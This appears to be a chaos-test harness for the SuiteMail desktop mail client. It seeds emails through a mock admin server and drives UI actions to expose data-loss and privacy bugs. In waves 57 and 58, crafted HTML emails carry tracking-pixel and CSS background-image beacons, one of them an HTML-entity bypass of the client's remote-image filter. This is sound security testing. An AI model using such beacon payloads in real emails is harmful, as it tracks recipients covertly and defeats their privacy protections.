        to: [mb.email],
        subject: originalSubject,
        date: new Date(now - 60_000),
        messageId: originalMessageId,
        textBody: `Important received INBOX email for ${mb.accountId} (Wave 55) — must NOT be deleted when reply draft is deleted!`,
      });
      const draftRaw = buildMimeMessage({
        from: mb.email,
        to: [`sender-${mb.accountId}@wave55.test`],
        subject: draftSubject,
        date: new Date(now - 10_000),
        messageId: draftMessageId,
        inReplyTo: originalMessageId,
        references: [originalMessageId],
        textBody: `Unfinished reply draft for ${mb.accountId} (Wave 55) — user decides to delete this draft from Drafts view.`,
      });

      const injected = await adminFaultJson<{ ok: boolean; gmailThreadId?: string }>(
        ep.adminUrl,
        "/fault/inject-reply-draft-thread",
        {
          providerKind: mb.providerKind,
          email: mb.email,
          originalRawBase64: origRaw.toString("base64"),
          draftRawBase64: draftRaw.toString("base64"),
        },
      );

      if (mb.providerKind === "gmail") {
        if (!injected.gmailThreadId) {
          throw new Error("Gmail inject-reply-draft-thread did not return gmailThreadId");
        }
        const res = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/drafts`, {
          method: "POST",
          headers: { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" },
          body: JSON.stringify({
            message: {
              raw: draftRaw.toString("base64url"),
              threadId: injected.gmailThreadId,
            },
          }),
        });
        if (!res.ok) throw new Error(`Gmail POST /drafts failed: HTTP ${res.status}`);
      }

      return `orig=${originalSubject}, draft=${draftSubject}`;
    });
  }

  // Phase 2: Sync so SuiteMail ingests all 5 multi-message threads (INBOX + DRAFT)
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Phase 3: Delete each reply draft via the real Drafts view UI context menu ("Delete")
  for (const plan of plans) {
    const { mb, originalSubject, draftSubject } = plan;
    await safeAttack("wave55-reply-draft-preserve", mb.accountId, `${mb.providerKind}-ui-delete-reply-draft`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string }>(ep.adminUrl, "/fault/ui-delete-draft", {
        accountId: mb.accountId,
        email: mb.email,
        subject: draftSubject,
      });
      await adminFault(ep.adminUrl, "/fault/record-ui-reply-draft-preserve", {
        accountId: mb.accountId,
        providerKind: mb.providerKind,
        email: mb.email,
        originalSubject,
        draftSubject,
        uiDeleteOk: res.ok,
        uiDeleteError: res.error,
      });
      return `deletedReplyDraft=${draftSubject} ok=${res.ok}${res.error ? ` err=${res.error}` : ""}`;
    });
  }

  // Phase 4: Sync after Drafts-view delete so post-delete state settles cleanly
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 56: Live UI "Empty Trash now" Partial-Thread INBOX Preservation.
 *
 * Targets a catastrophic server + local data-loss bug in `EmailList.tsx:handleEmptyTrash`
 * (lines 264-276) and `src/services/emailActions.ts` (lines 229-234, 493-507):
 *  - When a thread contains BOTH a received message in INBOX and a trashed reply in Trash,
 *    the thread appears in Trash view (`thread_labels` has both `INBOX` and `TRASH`).
 *  - Clicking "Empty Trash now" -> Confirm calls `permanentDeleteThread(accountId, id, [])`
 *    for every thread in Trash view.
 *  - `executeEmailAction()` resolves ALL messages in the thread (`SELECT id FROM messages
 *    WHERE account_id = $1 AND thread_id = $2`) without filtering to Trash-only messages,
 *    deletes the entire thread row from local SQLite, and calls `provider.permanentDelete()`
 *    on EVERY message in the thread — permanently destroying the non-trashed INBOX message
 *    on the remote server across IMAP, Proton, MS Graph, and EWS!
 */
async function runWave56UiEmptyTrashPreservesInbox(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  console.log("[chaos-attacker] === Wave 56: Live UI 'Empty Trash now' Partial-Thread INBOX Preservation ===");

  // Gmail disables Empty Trash in SuiteMail (`canPermanentlyDelete = provider !== "gmail_api"`),
  // so test all 4 providers where "Empty Trash now" is enabled.
  const providerKinds: Array<MailboxSpec["providerKind"]> = ["imap", "proton", "ews", "msgraph"];
  const targets = providerKinds
    .map((kind) => manifest.mailboxes.find((m) => m.providerKind === kind))
    .filter((m): m is MailboxSpec => Boolean(m));

  const tag = Date.now().toString(36);
  const now = Date.now();

  const plans = targets.map((mb) => {
    const originalSubject = `Wave56OrigInbox-${mb.accountId}-${tag}`;
    const trashedReplySubject = `Re: ${originalSubject}`;
    const pureTrashSubject = `Wave56PureTrash-${mb.accountId}-${tag}`;
    const originalMessageId = `<wave56-orig-${mb.accountId}-${tag}@wave56.test>`;
    const trashedReplyMessageId = `<wave56-trashed-reply-${mb.accountId}-${tag}@wave56.test>`;
    const pureTrashMessageId = `<wave56-pure-trash-${mb.accountId}-${tag}@wave56.test>`;
    return {
      mb,
      originalSubject,
      trashedReplySubject,
      pureTrashSubject,
      originalMessageId,
      trashedReplyMessageId,
      pureTrashMessageId,
    };
  });

  // Phase 1: Seed 1 received INBOX email + 1 trashed reply in the SAME thread + 1 pure-Trash control
  for (const plan of plans) {
    const {
      mb,
      originalSubject,
      trashedReplySubject,
      pureTrashSubject,
      originalMessageId,
      trashedReplyMessageId,
      pureTrashMessageId,
    } = plan;
    await safeAttack("wave56-empty-trash-preserve", mb.accountId, `${mb.providerKind}-seed-partial-trash-thread`, async () => {
      const origRaw = buildMimeMessage({
        from: `Important Client <client-${mb.accountId}@wave56.test>`,
        to: [mb.email],
        subject: originalSubject,
        date: new Date(now - 90_000),
        messageId: originalMessageId,
        textBody: `Important contract email in INBOX for ${mb.accountId} (Wave 56) — must NOT be deleted by Empty Trash!`,
      });
      const trashedReplyRaw = buildMimeMessage({
        from: `Important Client <client-${mb.accountId}@wave56.test>`,
        to: [mb.email],
        subject: trashedReplySubject,
        date: new Date(now - 30_000),
        messageId: trashedReplyMessageId,
        inReplyTo: originalMessageId,
        references: [originalMessageId],
        textBody: `Trashed reply in the same thread for ${mb.accountId} (Wave 56) — only this message is in Trash.`,
      });
      const pureTrashRaw = buildMimeMessage({
        from: `Promo Bot <promo-${mb.accountId}@wave56.test>`,
        to: [mb.email],
        subject: pureTrashSubject,
        date: new Date(now - 20_000),
        messageId: pureTrashMessageId,
        textBody: `Standalone trashed email for ${mb.accountId} (Wave 56) — should be permanently deleted by Empty Trash.`,
      });

      await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/inject-partial-trash-thread", {
        providerKind: mb.providerKind,
        email: mb.email,
        originalRawBase64: origRaw.toString("base64"),
        trashedReplyRawBase64: trashedReplyRaw.toString("base64"),
        pureTrashRawBase64: pureTrashRaw.toString("base64"),
      });

      return `orig=${originalSubject}, trashedReply=${trashedReplySubject}, pureTrash=${pureTrashSubject}`;
    });
  }

  // Phase 2: Sync so SuiteMail ingests all mixed (INBOX+TRASH) and pure-Trash threads
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Phase 3: Click "Empty Trash now" -> Confirm in the live Trash view UI for each provider
  for (const plan of plans) {
    const { mb, originalSubject, trashedReplySubject, pureTrashSubject } = plan;
    await safeAttack("wave56-empty-trash-preserve", mb.accountId, `${mb.providerKind}-ui-empty-trash`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string }>(ep.adminUrl, "/fault/ui-empty-trash", {
        accountId: mb.accountId,
        email: mb.email,
        trashedReplySubject,
        pureTrashSubject,
      });
      await adminFault(ep.adminUrl, "/fault/record-ui-empty-trash-preserve", {
        accountId: mb.accountId,
        providerKind: mb.providerKind,
        email: mb.email,
        originalSubject,
        trashedReplySubject,
        pureTrashSubject,
        uiEmptyTrashOk: res.ok,
        uiEmptyTrashError: res.error,
      });
      return `emptyTrash ok=${res.ok}${res.error ? ` err=${res.error}` : ""}`;
    });
  }

  // Phase 4: Sync after Empty Trash so post-delete state converges
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 57: Live UI Print (`ThreadView.tsx:handlePrint`) Remote Image/CSS Beacon Leak &
 * Unsandboxed/No-CSP Same-Origin Print Iframe across all 5 providers (Gmail, IMAP, Proton, EWS, MS Graph).
 *
 * Delivers an HTML email containing both a remote `<img src>` tracking pixel and a remote CSS
 * `background-image: url(...)` beacon to 1 primary mailbox per provider, opens it in ThreadView
 * (where `block_remote_images` is enabled by default), and clicks the ActionBar Print button.
 *
 * Targets `ThreadView.tsx:256-300` (`handlePrint()`), which calls `sanitizeHtml(stripContractMarkup(msg.body_html))`
 * without checking `block_remote_images`, without calling `stripRemoteImages()`, and writes the result
 * into an unsandboxed same-origin `<iframe>` with no Content-Security-Policy `<meta>` tag.
 */
async function runWave57UiPrintBeaconLeakAndIframeIsolation(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  console.log("[chaos-attacker] === Wave 57: Live UI Print Remote Image/CSS Beacon Leak & Iframe Isolation ===");

  const providerKinds: Array<MailboxSpec["providerKind"]> = ["gmail", "imap", "proton", "ews", "msgraph"];
  const targets = providerKinds
    .map((kind) => manifest.mailboxes.find((m) => m.providerKind === kind))
    .filter((m): m is MailboxSpec => Boolean(m));

  const tag = Date.now().toString(36);
  const now = Date.now();

  const plans = targets.map((mb) => {
    const subject = `Wave57PrintBeacon-${mb.accountId}-${tag}`;
    const imgBeaconUrl = `${ep.adminUrl}/print-beacon/wave57-img-${mb.accountId}-${tag}.png`;
    const cssBeaconUrl = `${ep.adminUrl}/print-beacon/wave57-css-${mb.accountId}-${tag}.png`;
    return { mb, subject, imgBeaconUrl, cssBeaconUrl };
  });

  // Phase 1: Deliver 1 crafted email per provider with remote <img> + CSS background-image beacons
  for (const plan of plans) {
    const { mb, subject, imgBeaconUrl, cssBeaconUrl } = plan;
    await safeAttack("wave57-ui-print-security", mb.accountId, `${mb.providerKind}-deliver-print-beacon`, async () => {
      const raw = buildMimeMessage({
        from: `Print Tracker <w57-tracker@wave57.test>`,
        to: [mb.email],
        subject,
        date: new Date(now - 5_000),
        messageId: `<wave57-${mb.accountId}-${tag}@wave57.test>`,
        textBody: `Wave 57 print beacon security test for ${mb.accountId}.`,
        htmlBody: `<html><body><p>Wave 57 print beacon security test for ${mb.accountId}.</p><img src="${imgBeaconUrl}" width="1" height="1" alt="" /><div style="background-image: url(${cssBeaconUrl}); width: 10px; height: 10px;">print-css-probe</div></body></html>`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `subject=${subject}`;
    });
  }

  // Sync so SuiteMail ingests all 5 messages into SQLite INBOX
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Phase 2: Open each thread in ThreadView and click ActionBar Print button
  for (const plan of plans) {
    const { mb, subject } = plan;
    await safeAttack("wave57-ui-print-security", mb.accountId, `${mb.providerKind}-ui-print-thread`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        error?: string;
        observation?: {
          printCalled: boolean;
          sandboxAttr: string | null;
          cspMetaContents: string[];
          iframeImgSrcs: string[];
          iframeCssBeaconStyles: string[];
        };
      }>(ep.adminUrl, "/fault/ui-print-thread", {
        accountId: mb.accountId,
        providerKind: mb.providerKind,
        email: mb.email,
        subject,
      });
      const obs = res.observation;
      return `ok=${res.ok} printCalled=${obs?.printCalled ?? false} sandbox=${obs?.sandboxAttr ?? "null"} cspCount=${obs?.cspMetaContents.length ?? 0} imgs=${obs?.iframeImgSrcs.length ?? 0} cssBeacons=${obs?.iframeCssBeaconStyles.length ?? 0}${res.error ? ` err=${res.error}` : ""}`;
    });
  }

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 58: Live UI Composer Quoted Preview CSS `url(&quot;http://...&quot;)` Entity Beacon Bypass.
 *
 * Targets `src/utils/imageBlocker.ts:18-23,62-66,76-79` (`stripRemoteImages` / `stripCssRemoteUrls`)
 * + `src/components/composer/Composer.tsx:1178-1185`:
 *   1. Deliver a normal HTML email to all 5 providers containing:
 *      - standard single-quoted `style='background-image: url("http://...")'` (which DOMPurify
 *        `sanitizeHtml()` re-serializes as `style="background-image: url(&quot;http://...&quot;)"`), and
 *      - explicit `style="background-image: url(&quot;http://...&quot;)"`.
 *   2. Open Reply on each thread via ContextMenuPortal and click "Show quoted text" in Composer
 *      (where `blockQuotedImages` is `true` by default).
 *   3. Because `stripCssRemoteUrls()` only decodes CSS backslash escapes (`\hex`) and does not
 *      decode HTML entities (`&quot;`, `&#34;`, `&#x22;`, etc.) inside `style="..."`, the regex
 *      `/url\(\s*(["']?)(https?:\/\/[^)"']*)\1\s*\)/gi` fails to match `url(&quot;http://...&quot;)`.
 *   4. React mounts the unstripped HTML into the main Electron window (no `img-src` CSP), Chromium
 *      decodes `&quot;` back to `"` when parsing the `style` attribute, and fires live HTTP GET
 *      tracking requests to the remote server.
 */
async function runWave58UiQuotedCssEntityBeaconBypass(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  console.log("[chaos-attacker] === Wave 58: Live UI Composer Quoted CSS Entity url(&quot;...&quot;) Beacon Bypass ===");

  const providerKinds: Array<MailboxSpec["providerKind"]> = ["gmail", "imap", "proton", "ews", "msgraph"];
  const targets = providerKinds
    .map((kind) => manifest.mailboxes.find((m) => m.providerKind === kind))
    .filter((m): m is MailboxSpec => Boolean(m));

  const tag = Date.now().toString(36);
  const now = Date.now();

  const plans = targets.map((mb) => {
    const subject = `Wave58QuotedCssEntity-${mb.accountId}-${tag}`;
    const dblQuoteBeaconUrl = `${ep.adminUrl}/css-entity-beacon/wave58-dblquote-${mb.accountId}-${tag}.png`;
    const entityBeaconUrl = `${ep.adminUrl}/css-entity-beacon/wave58-entity-${mb.accountId}-${tag}.png`;
    return { mb, subject, dblQuoteBeaconUrl, entityBeaconUrl };
  });

  // Phase 1: Deliver crafted HTML emails to INBOX across all 5 providers
  for (const plan of plans) {
    const { mb, subject, dblQuoteBeaconUrl, entityBeaconUrl } = plan;
    await safeAttack("wave58-ui-quoted-css-entity", mb.accountId, `${mb.providerKind}-deliver-css-entity-beacon`, async () => {
      const raw = buildMimeMessage({
        from: `CSS Entity Tracker <w58-tracker@wave58.test>`,
        to: [mb.email],
        subject,
        date: new Date(now - 5_000),
        messageId: `<wave58-${mb.accountId}-${tag}@wave58.test>`,
        textBody: `Wave 58 quoted CSS entity beacon test for ${mb.accountId}.`,
        htmlBody: `<html><body><p>Wave 58 quoted CSS entity beacon test for ${mb.accountId}.</p><div style='background-image: url("${dblQuoteBeaconUrl}"); width: 24px; height: 24px;'>dblquote-css-probe</div><div style="background-image: url(&quot;${entityBeaconUrl}&quot;); width: 24px; height: 24px;">entity-css-probe</div></body></html>`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `subject=${subject}`;
    });
  }

  // Sync so SuiteMail ingests all 5 messages into SQLite INBOX
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Phase 2: Right-click Reply -> click "Show quoted text" in Composer and inspect DOM + live HTTP beacons
  for (const plan of plans) {
    const { mb, subject } = plan;
    await safeAttack("wave58-ui-quoted-css-entity", mb.accountId, `${mb.providerKind}-ui-reply-expand-quote`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        error?: string;
        observation?: {
          quoteExpanded: boolean;
          leakedInlineStyles: string[];
          leakedComputedBgUrls: string[];
        };
      }>(ep.adminUrl, "/fault/ui-reply-expand-quote", {
        accountId: mb.accountId,
        providerKind: mb.providerKind,
        email: mb.email,
        subject,
      });
      const obs = res.observation;
      return `ok=${res.ok} expanded=${obs?.quoteExpanded ?? false} leakedInline=${obs?.leakedInlineStyles.length ?? 0} leakedBg=${obs?.leakedComputedBgUrls.length ?? 0}${res.error ? ` err=${res.error}` : ""}`;
    });
  }

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 59: Live UI Reply RFC 5322 `In-Reply-To` & `References` Threading Headers
 * (InlineReply + Full Composer) across all 5 providers.
 *
 * Targets:
 * - `src/components/email/InlineReply.tsx:252` (`inReplyTo: lastMessage?.id`)
 * - `src/components/email/ThreadView.tsx:196,221,252` (`inReplyToMessageId: lastMessage.id`)
 * - `src/components/composer/Composer.tsx:593` (`inReplyTo: state.inReplyToMessageId ?? undefined`)
 * - `src/components/ui/ContextMenuPortal.tsx:299,327,351,703,728,751`
 *
 * Delivers a message with a known RFC 5322 `Message-ID` and `References` header to INBOX
 * on all 5 providers, then sends both an InlineReply and a Full Composer Reply via the live UI
 * and inspects the resulting RFC 5322 headers on the server Sent/SMTP copies.
 */
async function runWave59UiReplyThreadingHeaders(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  console.log("[chaos-attacker] === Wave 59: Live UI Reply RFC 5322 In-Reply-To & References Headers ===");

  const primaryAccountIds = new Set(["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"]);
  const targets = manifest.mailboxes.filter((m) => primaryAccountIds.has(m.accountId));
  const tag = Date.now().toString(36);
  const now = Date.now();

  const plans = targets.map((mb) => {
    const subject = `Wave59ReplyThreading-${mb.accountId}-${tag}`;
    const expectedAncestorMessageId = `<w59-ancestor-${mb.accountId}-${tag}@wave59.test>`;
    const expectedParentMessageId = `<w59-leaf-${mb.accountId}-${tag}@wave59.test>`;
    const inlineReplyToken = `Wave59InlineReplyToken-${mb.accountId}-${tag}`;
    const composerReplyToken = `Wave59ComposerReplyToken-${mb.accountId}-${tag}`;
    return {
      mb,
      subject,
      expectedAncestorMessageId,
      expectedParentMessageId,
      inlineReplyToken,
      composerReplyToken,
    };
  });

  // Phase 1: Deliver parent message with explicit RFC 5322 Message-ID & References to INBOX
  for (const plan of plans) {
    const { mb, subject, expectedAncestorMessageId, expectedParentMessageId } = plan;
    await safeAttack("wave59-reply-threading-headers", mb.accountId, `${mb.providerKind}-deliver-parent`, async () => {
      const raw = buildMimeMessage({
        from: `Thread Partner <partner-${mb.accountId}@wave59.test>`,
        to: [mb.email],
        subject,
        date: new Date(now - 10_000),
        messageId: expectedParentMessageId,
        inReplyTo: expectedAncestorMessageId,
        references: [expectedAncestorMessageId],
        textBody: `Wave 59 parent email for ${mb.accountId}. Please reply to verify RFC 5322 In-Reply-To and References headers.`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `subject=${subject} msgId=${expectedParentMessageId}`;
    });
  }

  // Sync so SuiteMail ingests all 5 parent messages into SQLite INBOX
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Phase 2: Send both InlineReply and Full Composer Reply on all 5 providers
  for (const plan of plans) {
    const { mb, subject, expectedAncestorMessageId, expectedParentMessageId, inlineReplyToken, composerReplyToken } =
      plan;
    let storedParentInternalId: string | null = null;
    let storedParentMessageIdHeader: string | null = null;

    await safeAttack("wave59-reply-threading-headers", mb.accountId, `${mb.providerKind}-ui-inline-and-composer-reply`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        error?: string;
        threadId?: string;
        storedParentInternalId: string | null;
        storedParentMessageIdHeader: string | null;
      }>(ep.adminUrl, "/fault/ui-reply-threading-send", {
        accountId: mb.accountId,
        email: mb.email,
        subject,
        inlineReplyToken,
        composerReplyToken,
      });
      if (!res.ok) throw new Error(`UI reply threading send failed: ${res.error ?? "unknown"}`);
      storedParentInternalId = res.storedParentInternalId;
      storedParentMessageIdHeader = res.storedParentMessageIdHeader;
      return `internalId=${storedParentInternalId} msgIdHdr=${storedParentMessageIdHeader}`;
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-reply-threading", {
      accountId: mb.accountId,
      providerKind: mb.providerKind,
      email: mb.email,
      subject,
      expectedParentMessageId,
      expectedAncestorMessageId,
      storedParentInternalId,
      storedParentMessageIdHeader,
      inlineReplyToken,
      composerReplyToken,
    });
  }

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Settle sync
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));
}

/**
 * Wave 60: Live UI InlineReply Forward (`Forward (f)`) — Recipient Input,
 * Forwarded Body & Attachment Preservation across all 5 providers.
 *
 * Targets:
 * - `src/components/email/InlineReply.tsx:147,196,223,307-328,437,482,634`
 * - `src/hooks/useKeyboardShortcuts.ts:340-345` (`f` shortcut dispatches `suitemail-inline-reply` with `mode: "forward"`)
 *
 * Delivers an email with a known body token and a real non-inline attachment to INBOX
 * on all 5 providers, clicks the InlineReply "Forward" button, inspects whether a
 * usable recipient input exists and whether Send is guarded when `to=[]`, then expands
 * to full Composer (if needed), addresses and sends the forward, and verifies the sent
 * email preserves both the original forwarded body and attachment.
 */
async function runWave60UiInlineForward(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  console.log("[chaos-attacker] === Wave 60: Live UI InlineReply Forward (Recipient, Body & Attachment) ===");

  const primaryAccountIds = new Set(["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"]);
  const targets = manifest.mailboxes.filter((m) => primaryAccountIds.has(m.accountId));
  const tag = Date.now().toString(36);
  const now = Date.now();

  const plans = targets.map((mb) => {
    const subject = `Wave60InlineForward-${mb.accountId}-${tag}`;
    const originalBodyToken = `Wave60OriginalBodyToken-${mb.accountId}-${tag}`;
    const attachmentFilename = "wave60-contract.txt";
    const attachmentPayload = `Wave60AttachmentPayload-${mb.accountId}-${tag}`;
    const forwardNoteToken = `Wave60ForwardNote-${mb.accountId}-${tag}`;
    const forwardTo = `forward-target-${mb.accountId}@wave60.test`;
    return {
      mb,
      subject,
      originalBodyToken,
      attachmentFilename,
      attachmentPayload,
      forwardNoteToken,
      forwardTo,
    };
  });

  // Phase 1: Deliver message with body token + real attachment to INBOX on all 5 providers
  for (const plan of plans) {
    const { mb, subject, originalBodyToken, attachmentFilename, attachmentPayload } = plan;
    await safeAttack("wave60-inline-forward", mb.accountId, `${mb.providerKind}-deliver-with-attachment`, async () => {
      const raw = buildMimeMessage({
        from: `Contract Sender <sender-${mb.accountId}@wave60.test>`,
        to: [mb.email],
        subject,
        date: new Date(now - 10_000),
        messageId: `<w60-orig-${mb.accountId}-${tag}@wave60.test>`,
        textBody: `Confidential briefing for ${mb.accountId}: ${originalBodyToken}`,
        htmlBody: `<p>Confidential briefing for ${mb.accountId}: <strong>${originalBodyToken}</strong></p>`,
        attachments: [
          {
            filename: attachmentFilename,
            contentType: "text/plain",
            content: Buffer.from(attachmentPayload, "utf8"),
          },
        ],
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `subject=${subject} attachment=${attachmentFilename}`;
    });
  }

  // Sync so SuiteMail ingests all 5 messages into SQLite INBOX
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Phase 2: Click InlineReply Forward, inspect inline UI, expand to Composer if needed, and send
  for (const plan of plans) {
    const {
      mb,
      subject,
      originalBodyToken,
      attachmentFilename,
      attachmentPayload,
      forwardNoteToken,
      forwardTo,
    } = plan;

    let uiOk = false;
    let uiError: string | undefined;
    let openedComposerDirectly = false;
    let inlineHasRecipientInput = false;
    let inlineSendEnabledWithNoRecipient = false;
    let composerOpenedAfterExpand = false;

    await safeAttack("wave60-inline-forward", mb.accountId, `${mb.providerKind}-ui-inline-forward`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        error?: string;
        openedComposerDirectly: boolean;
        inlineHasRecipientInput: boolean;
        inlineSendEnabledWithNoRecipient: boolean;
        composerOpenedAfterExpand: boolean;
      }>(ep.adminUrl, "/fault/ui-inline-forward-test", {
        accountId: mb.accountId,
        email: mb.email,
        subject,
        forwardTo,
        forwardNoteToken,
      });
      uiOk = res.ok;
      uiError = res.error;
      openedComposerDirectly = res.openedComposerDirectly;
      inlineHasRecipientInput = res.inlineHasRecipientInput;
      inlineSendEnabledWithNoRecipient = res.inlineSendEnabledWithNoRecipient;
      composerOpenedAfterExpand = res.composerOpenedAfterExpand;
      if (!res.ok) throw new Error(`UI inline forward test failed: ${res.error ?? "unknown"}`);
      return `directComposer=${openedComposerDirectly} inlineTo=${inlineHasRecipientInput} sendEnabledEmptyTo=${inlineSendEnabledWithNoRecipient}`;
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-inline-forward", {
      accountId: mb.accountId,
      providerKind: mb.providerKind,
      email: mb.email,
      subject,
      originalBodyToken,
      attachmentFilename,
      attachmentPayload,
      forwardNoteToken,
      forwardTo,
      uiOk,
      uiError,
      openedComposerDirectly,
      inlineHasRecipientInput,
      inlineSendEnabledWithNoRecipient,
      composerOpenedAfterExpand,
    });
  }

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Settle sync
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));
}

/**
 * Wave 61: Live UI Unified Mailbox ("All Accounts") Move-to-Folder Cross-Account
 * Isolation & Exchange (EWS / MS Graph) Custom-Folder Move.
 *
 * Part A: Pins `useAccountStore.activeAccountId` to Gmail (mailbox[0]), switches
 * to "All Accounts" (UnifiedMailbox), opens a fresh INBOX thread from each of the
 * other 4 providers (IMAP, Proton, EWS, MS Graph), and moves it to Trash via
 * ActionBar -> MoveToFolderDialog. Exposes the cross-account bug where
 * ActionBar.tsx:681 / App.tsx:215 / MoveToFolderDialog.tsx:81 use `activeAccountId`
 * instead of `thread.accountId`, leaving the target thread unmoved while polluting
 * the wrong account's SQLite `thread_labels` and `pending_operations`.
 *
 * Part B: In single-account view for EWS and MS Graph, creates a custom server
 * folder, opens a fresh INBOX thread, and moves it to that custom folder via
 * MoveToFolderDialog. Exposes the bug in MoveToFolderDialog.tsx:89,195-207 where
 * `isImap` is false for EWS/MS Graph, causing `removeThreadLabel('INBOX')` to call
 * `provider.archive()` immediately after moving the message into the custom folder.
 */
async function runWave61UiUnifiedMoveAndExchangeFolderMove(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const seenProviders = new Set<string>();
  const targets = manifest.mailboxes.filter((m) => {
    if (seenProviders.has(m.providerKind)) return false;
    seenProviders.add(m.providerKind);
    return true;
  });

  const activeMb = targets.find((m) => m.providerKind === "gmail") ?? targets[0];
  if (!activeMb) return;
  const nonActiveTargets = targets.filter((m) => m.accountId !== activeMb.accountId);
  const ts = Date.now();

  // --- Part A: Inject fresh INBOX messages into all 4 non-active accounts ---
  const partAItems: Array<{
    mb: (typeof nonActiveTargets)[number];
    subject: string;
  }> = [];

  for (const mb of nonActiveTargets) {
    const subject = `W61-UNIFIED-MOVE-${mb.providerKind.toUpperCase()}-${ts}`;
    const msgId = `<w61-unified-${mb.providerKind}-${ts}@chaos.test>`;
    const raw = [
      `From: Unified Sender <unified-sender-${mb.providerKind}@chaos.test>`,
      `To: ${mb.email}`,
      `Subject: ${subject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: ${msgId}`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 61 Unified Mailbox Move-to-Folder test message for ${mb.accountId}.`,
    ].join("\r\n");

    await safeAttack("wave61-unified-inject", mb.accountId, `${mb.providerKind}-inject`, async () => {
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        rawBase64: Buffer.from(raw, "utf8").toString("base64"),
      });
    });
    partAItems.push({ mb, subject });
  }

  // --- Part B: Create custom folder + inject fresh INBOX message for EWS & MS Graph ---
  const exchangeTargets = targets.filter((m) => m.providerKind === "ews" || m.providerKind === "msgraph");
  const partBItems: Array<{
    mb: (typeof exchangeTargets)[number];
    subject: string;
    folderId: string;
    folderName: string;
  }> = [];

  for (const mb of exchangeTargets) {
    const folderName = `W61CustFolder-${mb.providerKind.toUpperCase()}`;
    let folderId = "";
    await safeAttack("wave61-exchange-create-folder", mb.accountId, `${mb.providerKind}-create-folder`, async () => {
      const res = await adminFaultJson<{ ok: boolean; folderId: string }>(
        ep.adminUrl,
        "/fault/create-exchange-folder",
        {
          providerKind: mb.providerKind,
          email: mb.email,
          folderName,
        },
      );
      folderId = res.folderId ?? "";
    });

    const subject = `W61-EXCHANGE-MOVE-${mb.providerKind.toUpperCase()}-${ts}`;
